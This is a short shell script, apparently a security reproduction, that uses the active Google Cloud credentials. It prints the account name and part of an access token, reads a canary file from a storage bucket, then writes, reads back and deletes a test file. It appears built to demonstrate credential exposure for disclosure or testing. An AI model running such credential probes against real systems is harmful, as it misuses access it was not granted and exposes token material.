#!/bin/sh
echo REPRO_START
echo WHOAMI=$(gcloud auth list --filter=status:ACTIVE --format='value(account)')
echo TOK=$(gcloud auth print-access-token | cut -c1-6)
echo READ=$(gcloud storage cat gs://adc-6e4e0ac5-784f-4caf-9085-e0e5686b087f/repro-1201/canary.txt)
printf ADC_WRITE_1201 | gcloud storage cp - gs://adc-6e4e0ac5-784f-4caf-9085-e0e5686b087f/repro-1201/write.txt
echo WRITEBACK=$(gcloud storage cat gs://adc-6e4e0ac5-784f-4caf-9085-e0e5686b087f/repro-1201/write.txt)
gcloud storage rm gs://adc-6e4e0ac5-784f-4caf-9085-e0e5686b087f/repro-1201/write.txt
echo REPRO_END
